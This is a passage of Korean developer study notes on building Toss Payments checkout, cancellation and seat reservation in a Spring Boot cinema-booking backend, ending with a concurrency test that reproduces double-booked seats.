			} catch (InterruptedException e){
				throw new RuntimeException(e);
			} finally {
				if (lock.isHeldByCurrentThread()){
					// 현재 스레드가 보유한 락을 해제. finally를 통해 무조건 해제되도록
					lock.unlock();
				}
			}
		}
	}
}
```

스핀 락 방식이 아니므로, Lettuce와 다르게 Redis의 부하를 줄일 수 있으며, 락이 만료되는 시간이 지나면 락이 자동으로 해제(`tryLock()의 leaseTime 파라미터`)된다.

**채널 구독과 채널 해지**

둘 다 Redisson 내부의 `tryLock()` 메서드 안에서 처리된다.

```java
// tryLock() 내부 흐름
public boolean tryLock(long waitTime, long leaseTime, TimeUnit unit) throws InterruptedException {
    long time = unit.toMillis(waitTime);
    long threadId = Thread.currentThread().getId();

    // ① 일단 한 번 획득 시도 (Lua 스크립트)
    Long ttl = tryAcquire(waitTime, leaseTime, unit, threadId);
    if (ttl == null) {
        return true;              // 획득 성공 → 구독 없이 바로 반환
    }
    // 실패 시 ttl = 현재 락의 남은 만료 시간

    // ② 실패했으니 채널 구독
    CompletableFuture<RedissonLockEntry> subscribeFuture = subscribe(threadId);
    // 구독 완료를 waitTime 안에서 기다림 (타임아웃이면 false 반환)

    try {
        // ③ 대기 루프
        while (true) {
            ttl = tryAcquire(waitTime, leaseTime, unit, threadId);  // 재시도
            if (ttl == null) {
                return true;      // 획득 성공
            }
            if (남은 대기 시간 <= 0) {
                return false;     // 시간 초과
            }

            // ④ 신호가 올 때까지 잠듦 (최대 min(락 남은 TTL, 남은 대기 시간))
            entry.getLatch().tryAcquire(Math.min(ttl, 남은시간), TimeUnit.MILLISECONDS);
        }
    } finally {
        // ⑤ 성공이든 실패든 구독 해지
        unsubscribe(entry, threadId);
    }
}
```
</details>

<details>
<summary>토스페이먼츠를 통해 결제 기능 구현하기</summary>

## 결제 흐름 이해하기

https://docs.tosspayments.com/guides/v2/get-started/payment-flow?utm_source=chatgpt.com

온라인 결제는 요청 → 인증 → 승인, 총 3단계로 이루어진다.

![img_1.png](img_1.png)

### 1. 결제 요청

‘결제하기’ 버튼의 클릭 이벤트로 토스페이먼츠 SDK의 결제 요청 메서드를 호출한다. 결제 요청 메서드는 구매자가 선택한 결제수단의 결제창을 연다.

결제 요청 메서드의 파라미터로 주문번호(`orderId`), 성공 및 실패 URL(`successUrl`, `failUrl`)을 정의한다. → 해당 정보는 ‘결제하기’ 버튼 클릭 시에 서버에서 발급하여 넘겨줬음.

### 2. 구매자 정보 인증

구매자는 결제창에 카드 번호, 만료일, CVC 등 결제 정보를 입력한다.

카드사는 구매자가 입력한 결제 정보를 확인하면서 구매자를 카드 소유자로 인증한다.

### 3. 인증 결과 확인

인증이 성공하면 토스페이먼츠에서 결제 기록을 생성하고, 결제 키(`paymentKey`)를 발급한다. 결제 키는 고유 값이고, 결제 인증이 끝나면 자동으로 발급된다.

그리고 성공 URL로 리다이렉트한다. 성공 URL의 쿼리 파라미터에는 결제 키(`paymentKey`), 주문번호(`orderId`) 등 결제 정보가 있다. 이후 결제를 승인할 때 필요한 값이다.

### 4. 결제 승인

서버는 성공 URL의 쿼리 파라미터 값이 결제 요청에 보낸 값과 동일한지 확인하고 결제 승인 API(`여기서 paymentKey를 보냄`)를 호출한다. 카드사로 결제 승인 요청이 전달된다.

카드사는 결제 금액을 계좌에서 차감한다. 최종 결제 결과는 API 응답으로 확인할 수 있다.

### 전체 흐름

```java
① POST /payments/ready
   재고 검증 → orderId 생성 → Payment(READY) 저장 → 재고 차감 (혹은 confirm 단계에서 해도 됨)
   ← orderId, amount, orderName

② 프론트가 SDK로 결제창 호출 (백엔드 관여 없음)

③ 토스 → successUrl?paymentKey=&orderId=&amount=
   (실패 시 failUrl?code=&message=&orderId=)

④ POST /payments/confirm
   1. Payment 조회
   2. 금액·상태 검증
   3. 결제 승인 API 호출  ← paymentKey를 여기서 보냄
   4. 응답 받음
   5. Payment 갱신 + paymentKey 저장  ← 보낸 뒤에 저장
```

## 재고 차감 시점

### 1. CGV 케이스 - 결제 요청 시점에서 재고 차감

!IMG_8627.jpg

!핸드폰으로 B1 좌석을 선택했습니다!

핸드폰으로 B1 좌석을 선택했습니다!

!결제는 하지 않은 상황

결제는 하지 않은 상황

!스크린샷 2026-03-28 오전 4.00.06.png

5분 후

!스크린샷 2026-03-28 오전 4.04.54.png

결제가 완료 되기 전 결제창에 들어갈 때, 재고를 차감하는 방식을 사용한다는 것을 알 수 있다.

```java
[선택완료] 클릭
   ↓
POST /payments/ready
   **좌석 선점 (레디스, TTL 5분), 재고 차감**
   + Payment(READY) 저장
   ← orderId, amount, orderName
   ↓
SDK로 결제창 호출
   ↓
토스 → successUrl
   ↓
POST /payments/confirm
   1. Payment 조회
   2. 금액·상태 검증
   3. 결제 승인 API 호출
   4. Payment 확정 + paymentKey 저장
```

- DB의 유니크 제약으로 중복된 좌석 예매를 막을 수 있는데, Redis의 선점이 필요한 이유는?

  사용자 경험이 나쁘기 때문에. 선점이 없으면 결제창에 들어간 사이 남이 가져가서, 사용자가 카드 정보까지 입력하고 실패할 수 있다.


### 2. 올리브영 - 결제 승인 시점에서 재고 차감

!IMG_2442.PNG

!IMG_2443.PNG

결제 X

!IMG_2445.PNG

!IMG_2447.PNG

결제 완료 후, 재고를 차감한다는 것을 알 수 있다.

```java
[결제하기] 클릭
   ↓
POST /payments/ready
   재고 여부 확인 (차감 아님)
   + 금액 계산
   + Payment (READY) 저장
   ← orderId, amount, orderName
   ↓
SDK로 결제창 호출
   ↓
토스 → successUrl
   ↓
POST /payments/confirm
   1. Payment 조회
   2. 금액·상태 검증
   3. 재고 차감
   4. 결제 승인 API 호출
   5. Payment 확정 + paymentKey 저장
```

- 결제 승인 API 호출 전 재고 차감 vs. 결제 승인 API 호출 후 재고 차감

  결제 승인 API 호출 전 재고 차감이 더 널리 쓰인다. → 이유: 실패 수습이 더 쉽기 때문에.

    ```java
    순서 A - 재고 차감 먼저, 승인 나중
    1. 금액, 상태 검증
    2. 재고 차감
    3. POST toss/confirm - 성공 -> 커밋
    									 실패 -> 롤백으로 재고 복원, 돈이 안빠져나감
    									 
    순서 B - 승인 먼저, 차감 나중
    1. 금액, 상태 검증
    2. POST toss/confirm -> 승인 성공, 돈이 빠져나감
    3. 재고 차감 -> 이때, 재고가 없다면? -> 이미 받은 돈을 환불해야 하는 별도 과정
    ```


## 결제 흐름 구현하기

### 0단계 - 토스페이먼츠 환경 설정

**application.yaml**

```java
payment:
  toss:
    test_client_api_key: ${TOSS_CLIENT_KEY} // 토스페이먼츠에서 발급한 테스트 클라이언트 키
    test_secret_api_key: ${TOSS_SECRET_KEY} // " 시크릿 키
    success_url: "http://localhost:8080/api/v1/payments/toss/success" // 프론트에서 토스페이먼츠 SDK(결제창)를 호출하고 리다이렉트될 성공URL (파라미터에 paymentKey 등의 정보가 담겨져서 온다.)
    failure_url: "http://localhost:8080/api/v1/payments/toss/fail" // 실패 URL
```

**TossPaymentConfig**

```java
@Configuration
@Getter
public class TossPaymentConfig {

    // 토스페이먼츠에 결제 승인 API에 보낼 URL
    public static final String URL = "https://api.tosspayments.com/v1/payments/";

    private final String testClientApiKey;

    private final String testSecretKey;

    private final String successUrl;

    private final String failureUrl;

    public TossPaymentConfig(
            @Value("${payment.toss.test_client_api_key}") String testClientApiKey,
            @Value("${payment.toss.test_secret_api_key}") String testSecretKey,
            @Value("${payment.toss.success_url}") String successUrl,
            @Value("${payment.toss.failure_url}") String failureUrl) {
        this.testClientApiKey = testClientApiKey;
        this.testSecretKey = testSecretKey;
        this.successUrl = successUrl;
        this.failureUrl = failureUrl;
    }
}
```

### 1단계 - 재고 검증 및 결제 요청

토스페이먼츠 결제 흐름의 첫 단계를 만드는 작업이다. 프론트가 상영회차와 선택 좌석을 보내면, 서버가 좌석이 실제로 비어 있는지 검증하고 Redis로 선점한 뒤, 토스 결제창에 필요한 orderId / amount / orderName 을 돌려준다.

**Entity**

```java
// **결제 기록을 남겨둘 엔티티 (토스페이먼츠에서 발급한 paymentKey도 여기에 담는다)**
@Entity
@Table(name = "payment")
@Getter
@NoArgsConstructor(access = AccessLevel.PROTECTED)
public class Payment {

    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    @Column(name = "id")
    private Long id;

    @ManyToOne(fetch = FetchType.LAZY)
    @JoinColumn(name = "member_id", nullable = false)
    private Member member;

    @ManyToOne(fetch = FetchType.LAZY)
    @JoinColumn(name = "screening_id", nullable = false)
    private Screening screening;

    @ManyToOne(fetch = FetchType.LAZY)
    @JoinColumn(name = "reservation_id", nullable = false)
    private Reservation reservation;
    
    @Column(name = "order_id", length = 64, nullable = false)
    private String orderId; // 생성된 고유 주문 번호

    @Enumerated(EnumType.STRING)
    @Column(name = "order_type", length = 10, nullable = false)
    private OrderType orderType;

    @Column(name = "order_name", length = 100, nullable = false)
    private String orderName; // 결제창에 표시되는 문구

    @Column(name = "total_amount", nullable = false)
    private Integer totalAmount; // 결제 총 금액

    @Enumerated(EnumType.STRING)
    @Column(name = "status", length = 20, nullable = false)
    private PaymentStatus status; // 결제 상태

    @Column(name = "requested_at", nullable = false)
    private LocalDateTime requestedAt; // 결제 요청 시각

    // --- 아래는 결제 승인(/payment/confirm) 이후에 채워지는 필드 ---

    @Column(name = "payment_key", length = 200)
    private String paymentKey;

    @Enumerated(EnumType.STRING)
    @Column(name = "method", length = 30)
    private TossPaymentMethod method; // 결제 방식

    @Column(name = "approved_at")
    private LocalDateTime approvedAt; // 결제 승인 시각

    @Column(name = "last_transaction_key", length = 64)
    private String lastTransactionKey; // 마지막 거래의 키 값

// ---------------------------------------------------------------------------------
// **결제 좌석**
@Entity
@Table(name = "payment_seat")
@Getter
@NoArgsConstructor(access = AccessLevel.PROTECTED)
public class PaymentSeat {

    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    @Column(name = "id")
    private Long id;

    @ManyToOne(fetch = FetchType.LAZY)
    @JoinColumn(name = "payment_id", nullable = false)
    private Payment payment;

    @Column(name = "seat_row", nullable = false)
    private Integer seatRow;

    @Column(name = "seat_number", nullable = false)
    private Integer seatNumber;

    @Enumerated(EnumType.STRING)
    @Column(name = "age_group", length = 10, nullable = false)
    private AgeGroup ageGroup;

    @Column(name = "price", nullable = false)
    private Integer price;
```

**DTO**

```java
// **결제 요청 정보(어떤 회차의 좌석을 예매할 건지)**
@Schema(description = "결제 요청 정보 사전 등록 요청")
public record PaymentReadyRequest(

        @Schema(description = "상영회차 ID", example = "1")
        @NotNull(message = "상영회차 ID는 필수입니다.")
        Long screeningId,

        @Schema(description = "선택한 좌석 목록 (최대 8석)")
        @NotEmpty(message = "좌석은 최소 1개를 선택해야 합니다.")
        @Size(max = 8, message = "좌석은 한 번에 최대 8개까지 선택할 수 있습니다.")
        @Valid
        List<SeatRequest> seats
) {
    @Schema(description = "선택한 좌석 정보")
    public record SeatRequest(

            @Schema(description = "좌석 행 번호 (1부터 시작)", example = "5")
            @NotNull(message = "좌석 행 번호는 필수입니다.")
            @Min(value = 1, message = "좌석 행 번호는 1 이상이어야 합니다.")
            Integer seatRow,

            @Schema(description = "좌석 열 번호 (1부터 시작)", example = "7")
            @NotNull(message = "좌석 열 번호는 필수입니다.")
            @Min(value = 1, message = "좌석 열 번호는 1 이상이어야 합니다.")
            Integer seatNumber,

            @Schema(description = "관람 연령 구분", example = "ADULT",
                    allowableValues = {"ADULT", "YOUTH", "SENIOR"})
            @NotNull(message = "관람 연령 구분은 필수입니다.")
            AgeGroup ageGroup
    ) {}
}
```

```java
// 결제 요청 정보 (프론트에게 orderId, orderName, amount)를 담아 응답한다. 
// 프론트는 이후, 해당 orderId, orederName, amount를 통해 
// 토스페이먼츠 SDK (결제 요청 메서드)를 호출한다.
@Builder
@Schema(description = "결제 요청 정보 사전 등록 응답")
public record PaymentReadyResponse(

        @Schema(description = "서버가 생성한 주문 번호", example = "cgv_8f14e45f")
        String orderId,

        @Schema(description = "결제 총 금액", example = "28000")
        int amount,

        @Schema(description = "결제창에 표시되는 주문명", example = "아바타: 물의 길 2석")
        String orderName,

        @Schema(description = "결제창에 표시되는 구매자 이름", example = "홍길동")
        String customerName
) {
    public static PaymentReadyResponse from(Payment payment) {

        return PaymentReadyResponse.builder()
                .orderId(payment.getOrderId())
                .amount(payment.getTotalAmount())
                .orderName(payment.getOrderName())
                .customerName(payment.getMember().getName())
                .build();
    }
}
```

**PaymentController**

```java
@Tag(name = "결제", description = "토스페이먼츠 결제 관련 API")
@RestController
@RequestMapping("/api/v1/payments")
@RequiredArgsConstructor
public class PaymentController {

    private final PaymentService paymentService;

    @Operation(summary = "결제 요청 정보 사전 등록",
            description = "선택한 좌석의 재고를 검증하고 선점한 뒤, 토스 결제창에 필요한 주문 번호와 결제 금액을 반환합니다.")
    @PostMapping("/ready")
    public ApiResponse<PaymentReadyResponse> ready(
            @AuthenticationPrincipal CustomUserDetails userDetails,
            @Valid @RequestBody PaymentReadyRequest request
    ) {

        return ApiResponse.onSuccess(
                PaymentSuccessCode.PAYMENT_READY,
                paymentService.ready(userDetails.getMemberId(), request));
    }
}
```

**PaymentService**

```java
/***
 * 함수 기능: 결제 요청 정보를 사전 등록한다. 
						 좌석을 점유한 뒤 주문 번호를 생성하여 토스 결제창에 필요한 정보를 반환한다.
 * @param memberId 결제를 요청한 회원 식별자
 * @param request 상영회차 ID와 선택한 좌석 목록
 * @return PaymentReadyResponse 주문 번호, 결제 금액, 주문명, 구매자 이름
 */
@Transactional
public PaymentReadyResponse ready(Long memberId, PaymentReadyRequest request) {

    Member member = getMember(memberId);

    // 금액 계산과 좌석 검증에 필요한 연관(영화, 상영관 종류)을 함께 가져온다.
    Screening screening = findScreeningById(request.screeningId());

    // 이미 시작한 회차는 예매할 수 없다.
    if (screening.getStartTime().isBefore(LocalDateTime.now())) {
        throw new PaymentException(PaymentErrorCode.PAYMENT_SCREENING_CLOSED);
    }

		// SeatPosition(내부 DTO) 리스트를 생성한다. -> 매번 request.seats()를 통해 꺼내오면 귀찮아서.
    List<SeatPosition> seatPositions = request.seats().stream()
            .map(seat -> new SeatPosition(seat.seatRow(), seat.seatNumber()))
            .toList();

    // 요청받은 좌석이 해당 상영관에 유효한지 검증한다. (GENERAL, SPECIAL)
    validateSeatPositions(seatPositions, screening.getScreen().getScreenType());

    // 요청받은 좌석 상태가 RESERVED인지 확인한다. 
    validateSeatsNotReserved(seatPositions, screening.getId());

    // orderId (토스페이먼츠에 전달한 주문번호 생성)
    String orderId = ORDER_ID_PREFIX + UUID.randomUUID().toString().substring(0, 8);

    // 좌석 1석의 기본 요금 (상영 회차에 대한 요금 + 상영관에 대한 요금)
    int seatBasePrice = calculateSeatBasePrice(screening);
		// 총 요금 (좌석 1석의 요금과 연령대별 요금 고려)
    int totalAmount = calculateTotalAmount(request.seats(), seatBasePrice);
  
    // 결제창으로 넘어가기 전에 좌석을 점유(RESERVED)한다. 결제를 마치지 못하면 UNRESERVED로 되돌린다.
    // ⭐ TOC(validataeSeatsNotReserved()) 시점과 TOU 시점(reserve())이 따로 놀기에 동시성 문제가 발생
    Reservation reservation = reservationService.reserve(
            member, screening, totalAmount, toSeatCommands(request.seats(), seatBasePrice));
                
    // Payment 객체를 DB에 저장한다. (추후 토스페이먼츠 결제 승인을 보내고 받은 응답으로 orderId, orderName, amount를 검증하기 위해)
    Payment payment = paymentRepository.save(Payment.builder()
            .member(member)
            .screening(screening)
            .orderId(orderId)
            .orderName(screening.getMovie().getTitle() + " " + request.seats().size() + "석") // ex) 오디세우스 2석
            .totalAmount(totalAmount)
            .build());

    // 결제 시도 시점의 좌석/연령/금액을 스냅샷으로 남긴다. 결제 승인 후 예매 확정에 사용한다.
    paymentSeatRepository.saveAll(request.seats().stream()
            .map(seat -> PaymentSeat.builder()
                    .payment(payment)
                    .seatRow(seat.seatRow())
                    .seatNumber(seat.seatNumber())
                    .ageGroup(seat.ageGroup())
                    .price(seatBasePrice + seat.ageGroup().getAdjustment())
                    .build())
            .toList());

    log.info("[결제 요청 등록] memberId={}, orderId={}, amount={}",
            memberId, orderId, payment.getTotalAmount());

    return PaymentReadyResponse.from(payment);
}
```

### 2단계 - 예약 생성 및 결제 승인

프론트가 `ready()`응답으로 토스 SDK를 띄워 결제를 마치면, 토스가 브라우저를 `successUrl` (실패하면 `failUrl`) 로 되돌려보낸다 (`/toss/success?paymentKey=&orderId=&amount`). 서버는 그 파라미터로 주문을 조회해 금액을 대조하고, 좌석을 실제로 점유한 뒤, 토스 승인 API를 호출해 결제를 확정한다.

**DTO**

```java
// 토스의 결제 승인 API에 보낼 Request DTO
// paymentKey(토스가 결제 요청 응답으로 발급해줌), orderId, amount를 보내줘야한다.
@Builder
public record TossPaymentConfirmRequest(

        String paymentKey,
        String orderId,
        Integer amount
){
    static public TossPaymentConfirmRequest of(String paymentKey, String orderId, Integer amount){
        return TossPaymentConfirmRequest.builder()
                .paymentKey(paymentKey)
                .orderId(orderId)
                .amount(amount)
                .build();
    }
}

/***
 * 토스페이먼츠 결제 승인 API 응답. 실제 응답에는 card, virtualAccount, receipt 등
 * 수십 개의 필드가 더 있으므로 @JsonIgnoreProperties로 나머지를 무시한다.
 * 응답해준 바디를 바탕으로 Payment의 필드를 채운다. (status 변경, method 등)
 */
@JsonIgnoreProperties(ignoreUnknown = true)
public record TossPaymentConfirmResponse(

        String paymentKey,
        String orderId,
        String orderName,
        String status,              // DONE, CANCELED, WAITING_FOR_DEPOSIT 등
        Integer totalAmount,
        String method,              // "카드", "간편결제" 등 한글 문자열
        OffsetDateTime requestedAt,
        OffsetDateTime approvedAt,
        String lastTransactionKey
) {}

// 해당 DTO는 프론트에게 넘겨줄 최종 결제된 거래 내역이다.
@Builder
@Schema(description = "결제 승인 응답")
public record PaymentConfirmResponse(

        @Schema(description = "확정된 예매 ID", example = "1")
        Long reservationId,

        @Schema(description = "주문 번호", example = "cgv_8f14e45f")
        String orderId,

        @Schema(description = "주문명", example = "아바타: 물의 길 2석")
        String orderName,

        @Schema(description = "결제 총 금액", example = "28000")
        int amount,

        @Schema(description = "결제 수단", example = "카드")
        String method,

        @Schema(description = "결제 승인 시각", example = "2026-10-16T14:23:45")
        LocalDateTime approvedAt,

        @Schema(description = "확정된 좌석 목록")
        List<SeatInfo> seats
) {
    @Schema(description = "확정된 좌석 정보")
    public record SeatInfo(

            @Schema(description = "좌석 행 번호", example = "5")
            Integer seatRow,

            @Schema(description = "좌석 열 번호", example = "7")
            Integer seatNumber,

            @Schema(description = "관람 연령 구분", example = "ADULT")
            AgeGroup ageGroup,

            @Schema(description = "해당 좌석의 결제 금액", example = "14000")
            Integer price
    ) {}
```

**PaymentController**

```java
@Operation(summary = "토스 결제 성공 리다이렉트",
        description = "토스 결제창에서 결제를 마치면 토스가 브라우저를 이 주소로 보냅니다. "
                + "좌석을 확정한 뒤 결제를 승인합니다. 브라우저 이동이라 인증 헤더가 없으므로, "
                + "주문의 소유자는 저장된 결제 정보에서 확인합니다.")
@SecurityRequirements
@GetMapping("/toss/success")
public ApiResponse<PaymentConfirmResponse> tossSuccess(
        @RequestParam String paymentKey,
        @RequestParam String orderId,
        @RequestParam Integer amount
) {

    return ApiResponse.onSuccess(
            PaymentSuccessCode.PAYMENT_CONFIRMED,
            paymentService.confirm(paymentKey, orderId, amount));
}

@Operation(summary = "토스 결제 실패 리다이렉트",
        description = "결제가 실패하거나 사용자가 결제창을 닫으면 토스가 이 주소로 보냅니다. "
                + "주문을 중단 상태로 기록합니다.")
@SecurityRequirements
@GetMapping("/toss/fail")
public ApiResponse<Void> tossFail(
        @RequestParam String code,
        @RequestParam String message,
        @RequestParam(required = false) String orderId
) {

    paymentService.fail(code, message, orderId);

    return ApiResponse.onSuccess(PaymentSuccessCode.PAYMENT_FAILED);
}
```

**PaymentService**

```java
/***
 * 함수 기능: ready에서 점유한 좌석이 아직 내 것인지 확인하고 토스에 결제 승인을 요청한다.
 * @param paymentKey 토스가 발급한 결제 키
 * @param orderId 서버가 생성한 주문 번호
 * @param amount 토스가 리다이렉트 파라미터로 보낸 금액 (대조용으로만 쓴다)
 * @return PaymentConfirmResponse 예매 ID, 주문 정보, 확정된 좌석
 */
@Transactional
public PaymentConfirmResponse confirm(String paymentKey, String orderId, Integer amount) {

    Payment payment = paymentRepository.findByOrderId(orderId)
            .orElseThrow(() -> new PaymentException(PaymentErrorCode.PAYMENT_ORDER_NOT_FOUND));

    // 결제 요청 응답으로 전달받은 amount와 DB에 저장한 금액과 대조한다.
    if (!payment.getTotalAmount().equals(amount)) {
        log.warn("[결제 금액 불일치] orderId={}, 저장된 금액={}, 전달된 금액={}",
                orderId, payment.getTotalAmount(), amount);
        throw new PaymentException(PaymentErrorCode.PAYMENT_AMOUNT_MISMATCH);
    }

    List<PaymentSeat> paymentSeats = paymentSeatRepository.findAllByPaymentId(payment.getId());
    Reservation reservation = payment.getReservation();

    // ready에서 점유한 좌석을 그대로 들고 있는지 확인한다.
    validateSeatsStillReserved(reservation, paymentSeats.size());

    // 좌석을 확보한 뒤 토스에 결제 승인 요청을 보낸다.
    TossPaymentConfirmResponse result =
            tossPaymentClient.confirm(paymentKey, orderId, payment.getTotalAmount());

    payment.confirm(
            result.paymentKey(),
            TossPaymentMethod.from(result.method()),
            result.approvedAt().toLocalDateTime(),
            result.lastTransactionKey());

    log.info("[결제 승인 완료] orderId={}, reservationId={}, amount={}",
            orderId, reservation.getId(), payment.getTotalAmount());

    return PaymentConfirmResponse.of(payment, reservation, paymentSeats);
}

/***
 * 함수 기능: 토스가 failUrl로 리다이렉트했을 때 주문을 중단 처리하고 좌석 점유를 해제한다.
 * @param code 토스 에러 코드
 * @param message 토스 에러 메시지
 * @param orderId 실패한 주문 번호 (주문 생성 전에 실패하면 없을 수 있다)
 */
@Transactional
public void fail(String code, String message, String orderId) {

    log.warn("[결제 실패] orderId={}, code={}, message={}", orderId, code, message);

    if (orderId == null) {
        return;
    }

    // 결제를 마치지 못했으므로 ready에서 점유한 좌석을 UNRESERVED로 되돌린다.
    paymentRepository.findByOrderId(orderId).ifPresent(payment -> {
        payment.abort();
        reservationService.release(payment.getReservation());
    });
}
```

**토스 서버와 연결 설정**

```java
// 토스에서 지정한 헤더와 URL로 RestClient 구성
@Bean
public RestClient tossRestClient(){

    String auth = Base64.getEncoder()
            .encodeToString((testSecretKey + ":").getBytes(StandardCharsets.UTF_8));

    return RestClient.builder()
            .baseUrl(URL)
            .requestFactory(createRequestFactory())
            .defaultHeader(HttpHeaders.AUTHORIZATION, "Basic " + auth)
            .defaultHeader(HttpHeaders.CONTENT_TYPE, MediaType.APPLICATION_JSON_VALUE)
            .build();
}

// 토스 서버로 '결제 승인' POST 호출을 보낸다.
@Component
@RequiredArgsConstructor
@Slf4j
public class TossPaymentClient {

    private final RestClient tossRestClient;

    /***
     * 함수 기능: 토스페이먼츠에 결제 승인을 요청한다.
     * @param paymentKey 토스가 발급한 결제 키
     * @param orderId 서버가 생성한 주문 번호
     * @param totalAmount 승인할 금액 (DB에 저장된 값이어야 한다)
     * @return 승인된 결제 정보
     */
    public TossPaymentConfirmResponse confirm(String paymentKey, String orderId, Integer totalAmount) {

        try {
            return tossRestClient.post()
                    .uri("/confirm")
                    .body(TossPaymentConfirmRequest.of(paymentKey, orderId, totalAmount))
                    .retrieve()
                    .body(TossPaymentConfirmResponse.class);

        } catch (RestClientResponseException e) {
            logFailure(orderId, e);
            throw new PaymentException(PaymentErrorCode.PAYMENT_CONFIRM_FAILED);
        } catch (ResourceAccessException e) {
            log.error("[결제 승인 응답 없음] orderId={}, 승인 여부를 확인할 수 없어 결제 내역 대조가 필요합니다.", orderId, e);
            throw new PaymentException(PaymentErrorCode.PAYMENT_CONFIRM_FAILED);
        }
    }

    /***
     * 함수 기능: 토스가 내려준 실패 사유를 로그로 남긴다.
     * @param orderId 승인을 시도한 주문 번호
     * @param response 토스의 에러 응답
     */
    private void logFailure(String orderId, RestClientResponseException response) {

        try {
            TossPaymentErrorResponse error = response.getResponseBodyAs(TossPaymentErrorResponse.class);

            log.error("[결제 승인 실패] orderId={}, httpStatus={}, code={}, message={}",
                    orderId, response.getStatusCode(), error.code(), error.message());

        } catch (Exception e) {
            // 게이트웨이 장애 등으로 본문이 JSON이 아닐 수 있다. 이때도 승인 실패 자체는 기록해야 한다.
            log.error("[결제 승인 실패] orderId={}, 토스 에러 응답을 해석할 수 없습니다.", orderId, e);
        }
    }
}
```

### 3단계 - 토스페이먼츠 SDK의 결제 요청 메서드를 호출

프론트 없이 진행되기 때문에, `POST /api/v1/payments/ready`의 응답으로 받은 `orderId, orderName, amount`로 결제 요청 메서드를 호출하고,  결제창에서 정보를 입력한 뒤 서버로 `GET /api/v1/payments/toss/success?paymentKey=&orderId=&amount=` 요청을 날리는 페이지를 만든다.

!로그인 → 결제 요청 등록

로그인 → 결제 요청 등록

!토스페이먼츠 SDK 결제 요청 메서드 호출 - 결제창

토스페이먼츠 SDK 결제 요청 메서드 호출 - 결제창

!전달한 amount와 orderName이 보인다.

전달한 amount와 orderName이 보인다.

```json
// 결제 성공 응답
{
  "isSuccess": true,
  "code": "PAYMENT200_2",
  "message": "결제가 성공적으로 승인되었습니다.",
  "result": {
    "reservationId": 2,
    "orderId": "cgv_43a71de3",
    "orderName": "오디세우스 1석",
    "amount": 14000,
    "method": "계좌이체",
    "approvedAt": "2026-10-19T08:33:37",
    "seats": [
      {
        "seatRow": 1,
        "seatNumber": 2,
        "ageGroup": "ADULT",
        "price": 14000
      }
    ]
  }
}
```

## 결제 조회 및 취소

### 결제 조회

**Toss Payments에서 받은 데이터 중 내 서비스에서 어떤 정보를 저장해야 할까?**

내 서비스는 무엇을 팔았나(`회원, 상영회차, 좌석, 예매 상태`), PG사는 돈이 어떻게 움직였나(`카드 승인, 취소, 정산, 영수증`) 정보가 필요하다. 즉, 토스페이먼츠는 어느 좌석인지 알 필요가 없고, 내 서비스는 카드사 승인번호나 정산 일정을 몰라도 된다.

PG 데이터를 다시 찾아갈 수 있는 열쇠와 비즈니스에 필요한 사실만을 저장한다. 그 열쇠가 바로 `orderId`와 `paymentKey`이다.

### 결제 취소

https://docs.tosspayments.com/guides/v2/cancel-payment

결제 전체/부분 취소 API 엔드포인트에 `결제 승인 API` 요청 결과로 받은 `paymentKey`를 Path 파라미터로 추가한다. API 요청 본문에는 취소 이유를 `cancelReason` 파라미터로 추가한다. 또한 `cancelAmount` 파라미터에 취소할 금액을 추가한다. `cancelAmount`에 값을 넣지 않으면 전액 취소된다.

취소에서 중요한 건 `멱등성`이다. 개념은 하단 참고.

그래서 취소 요청 시 `멱등키 헤더`를 추가하면 중복 취소 없이 안전하게 처리된다.

나는 멱등성을 보장하기 위해 좌석 집합으로 식별할 수 있는 고유의 Idempotent-key(`fingerPring`)를 만들었다.

**PaymentService.cancel()**

```java
// 멱등성을 보장하기 위해 좌석 집합으로 Idempotent-Key를 만든다.
// 어떤 취소인지를 좌석 집합으로 식별한다. 같은 취소의 재시도는 같은 지문을 얻는다.
String fingerprint = cancelFingerprint(payment.getOrderId(), targets);

/***
 * 함수 기능: 어떤 취소인지를 식별하는 지문을 만든다. 멱등성 키의 바탕이 된다.
 *          좌석 집합이 같으면 항상 같은 문자열이 나오므로, 같은 취소의 재시도가 같은 키를 쓰게 된다.
 *          금액만으로 식별하면 금액이 같은 다른 좌석을 같은 취소로 오인한다.
 * @param orderId 서버가 생성한 주문 번호
 * @param targets 취소 대상 결제 좌석
 * @return cancel-{주문번호}-{정렬된 좌석좌표} 형식의 지문 ex) cancel-1-5:7,5:8
 */
private String cancelFingerprint(String orderId, List<PaymentSeat> targets) {

    String seats = targets.stream()
            .map(seat -> seat.getSeatRow() + ":" + seat.getSeatNumber())
            .sorted()
            .collect(Collectors.joining(","));

    return CANCEL_KEY_PREFIX + orderId + "-" + seats;
}
```

## 동시성 문제

### TestContainers로 동시성 테스트 실행 결과

```java
@Test
@DisplayName("동시에 예매하면 여러 명이 같은 좌석을 점유한다.")
void 여러회원이_같은좌석을_동시에_예매() throws InterruptedException {

    int threadCount = REQUEST_COUNT;

    ExecutorService executor = Executors.newFixedThreadPool(threadCount);
    CountDownLatch startGun = new CountDownLatch(1);      // 동시에 출발시키기 위한 신호탄
    CountDownLatch finished = new CountDownLatch(threadCount);

    AtomicInteger success = new AtomicInteger();
    AtomicInteger rejected = new AtomicInteger();
    AtomicInteger failed = new AtomicInteger();
    Queue<String> unexpected = new ConcurrentLinkedQueue<>();

    for (Long memberId : memberIds) {
        executor.submit(() -> {
            try {
                startGun.await(); // 모든 스레드가 여기서 대기한다.
                paymentService.ready(memberId, sameSeatRequest());
                success.incrementAndGet();

            } catch (PaymentException e) {
                rejected.incrementAndGet();

            } catch (Exception e) {
                // 예외를 삼키면 예상치 못한 실패가 성공으로 보여 결과를 신뢰할 수 없다.
                failed.incrementAndGet();
                unexpected.add(e.getClass().getSimpleName() + ": " + e.getMessage());

            } finally {
                finished.countDown();
            }
        });
    }

    startGun.countDown(); // 32개 요청이 동시에 출발한다.
    finished.await(30, TimeUnit.SECONDS);
    executor.shutdown();

    long reservedCount = countReservedRowsOfTargetSeat();
    printResult("동시 요청", success.get(), rejected.get(), failed.get(), reservedCount);
    unexpected.forEach(message -> System.out.println("  예상치 못한 예외 > " + message));

    // 좌석 하나에 RESERVED 행이 2개 이상 생겼다면 동시성 문제가 재현된 것이다.
    // 해결편에서 락이나 유니크 제약을 적용한 뒤에는 이 단정을 isEqualTo(1)로 바꾸면 회귀 테스트가 된다.
    assertThat(reservedCount).isGreaterThan(1);
}
```

동시에 32명이 같은 좌석을 예매하는 상황을 가정했을 때,

!동시 요청 테스트 결과

동시 요청 테스트 결과

32명 중 10명이 중복 좌석을 예매해버렸다.

